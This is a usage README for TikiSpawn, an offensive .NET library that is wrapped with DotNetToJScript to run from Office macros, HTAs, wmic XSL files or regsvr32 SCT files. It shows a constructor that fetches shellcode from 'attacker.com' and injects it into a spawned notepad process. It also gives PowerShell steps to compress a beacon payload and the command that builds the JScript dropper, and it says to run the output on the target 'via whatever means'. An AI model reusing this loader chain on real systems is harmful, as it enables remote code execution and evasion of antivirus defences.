TikiSpawn was designed as a .NET Class Library to be used with [DotNetToJScript](https://github.com/tyranid/DotNetToJScript).  DotNetToJScript is a tool that generates JScript, VBScript and VBA to bootstrap an arbitrary .NET assembly and class.  This allows us to embed .NET assemblies in files like Office Macros and HTAs; XSL stylesheets to execute via `wmic`; SCT files to execute via `regsvr32` and so on.

Unfortunately, the usefulness of this is waning since Microsoft started adding Defender signatures for it; and even made some changes in newer versions of Windows 10 and up to prevent execution.

## Usage
### Constructor

The `TikiSpawn` class has a default constructor, which expects the binary to spawn and a URL to fetch shellcode from. E.g.

```c#
public TikiSpawn()
{
   Flame(@"c:\windows\notepad.exe", "http://attacker.com/shellcode.txt");
}
```

### Shellcode
TikiSpawn uses gzip-compressed and base64 encoded shellcode. The repo contains a [PowerShell script](https://github.com/rasta-mouse/TikiTorch/blob/master/Get-CompressedShellcode.ps1) that will take a raw binary blob and output to the correct format.

```powershell
PS C:\> ipmo D:\Tools\TikiTorch\Get-CompressedShellcode.ps1
PS C:\> Get-CompressedShellcode -inFile D:\Payloads\beacon.bin | Out-File D:\Payloads\shellcode.txt
```

### DotNetToJScript
Convert `TikiSpawn.dll` into the desired format, e.g:

```
C:\>D:\Tools\DotNetToJScript\DotNetToJScript\bin\Debug\DotNetToJScript.exe -l JScript -v Auto -c TikiSpawn -o D:\Payloads\TikiSpawn.js D:\Tools\TikiTorch\TikiSpawn\bin\Release\TikiSpawn.dll
```

Then run the output on the target system via whatever means.